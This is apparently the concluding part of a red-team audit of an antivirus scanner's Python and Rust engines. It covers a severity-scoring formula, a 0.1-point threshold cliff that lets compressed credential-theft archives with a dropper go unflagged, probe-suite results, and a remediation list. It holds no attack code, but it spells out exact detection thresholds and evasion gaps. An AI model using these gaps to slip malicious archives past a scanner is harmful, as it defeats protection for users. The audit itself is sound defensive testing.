- **Exact Root Cause:**
  - Both Python (`HearthAV/src/scanning/hearthprobe.py:528`) and Rust (`HearthAV/core/crates/hearth-probe/src/lib.rs:303`) assign `archive.private_stores_v2` severity **`7.5`** (`stage = "stage0"`).
  - When corroborated by a plaintext `T3` dropper member (`ACG_STAGED_REMOTE_EXEC`, `severity = 7.5`, `stage = "stage2"`) inside a compressed `.tar.gz`, the fusion formula (`hearthprobe.py:207-212`, `lib.rs:623-632`) computes:
    $$\text{score} = \max(7.5, 7.5) + 0.5 \times (2 - 1) + 0.4 \times (2 - 1) + 0.0 = 8.4 < 8.5\ (\text{T4})$$
  - Previously, H7's `RT_C09` (which had a 3rd signal `archive.path_traversal`) and Rust's unit test `lib.rs:1980` (which used an uncompressed STORED ZIP where raw scanning also fired) masked this `0.1`-point calibration cliff. On a realistic compressed `.tar.gz` with 2 credential families + 1 active dropper (`GEN_19`), both engines miss `T4` by `0.1`!
- **Actionable Fix (Python & Rust):** Raise corroborated `archive.private_stores_v2` severity from `7.5` to **`8.0`** (consistent with high-severity corroborated multi-family credential theft paired with an active `T3+` payload; `8.0 + 0.5 + 0.4 = 8.9 -> T4`) identically in `hearthprobe.py:529` and `lib.rs:303`.

---

## H7 Post-Blue Baseline Confirmation (`S3_C4_BLUE_HARDENED`)

Cross-checked programmatically from [`research/scanner_v5/reports/s3_c4_blue_hardened/redteam_post_blue_merged.json`](../reports/s3_c4_blue_hardened/redteam_post_blue_merged.json):

| H7 Suite (90 Probes) | Pre-Blue (`H7`) | Post-Blue (`S3_C4_BLUE_HARDENED`) |
| :--- | :---: | :---: |
| Suite A — Evasion Recall (`32` probes) | `18.75%` (`6/32`) | **`100.0%`** (`32/32` PyHP, Static, & Rust) |
| Suite B — Benign-Twin FPR (`24` probes) | `58.33%` (`14/24`) | **`0.0%`** (`0/24` PyHP, Static, & Rust) |
| Suite C — Context/Sanitization/Coverage (`19` probes) | `68.42%` (`13/19`) | **`100.0%`** (`19/19`) |
| Suite D — Stress/Fuzz/ReDoS (`15` probes) | `100.0%` (`15/15`) | **`100.0%`** (`15/15`, `0` crashes/panics/hangs) |
| Suite E — Py↔Rust Parity (`90` probes) | `94.44%` (`85/90`) | **`100.0%`** (`90/90`, `0` diffs) |

---

## Conclusion & Recommended H10 Micro-Remediation Path

Blue-Team's H8a/H8b hardening achieved genuine architectural progress across **10 of 14 root-cause classes**, raising unseen threat recall to `90.0%` unified (`100.0%` Rust) and achieving `100%` generalization on complex anti-injection sanitization, idempotence, non-truncated provenance, `.tar.gz` coverage specificity, and adversarial stress resilience.

However, **Law 5 unseen generalization testing caught 5 concrete residual / overfitting defects** — most critically a **`50.0%` unified (`33.33%` PyHP/Rust) benign-twin FPR** (`GEN_13` `T3`, `GEN_14` `T4`, `GEN_15` Static) plus a Python-only Stage 1 depth-0 evasion (`GEN_02`) and a `0.1`-point `T4` corroboration threshold cliff (`GEN_19`). Therefore, the honest formal verdict for `H9` is **`REJECT`**, with a clear, minimal 5-point remediation list for `H10` before re-auditing under a fresh unseen probe set.
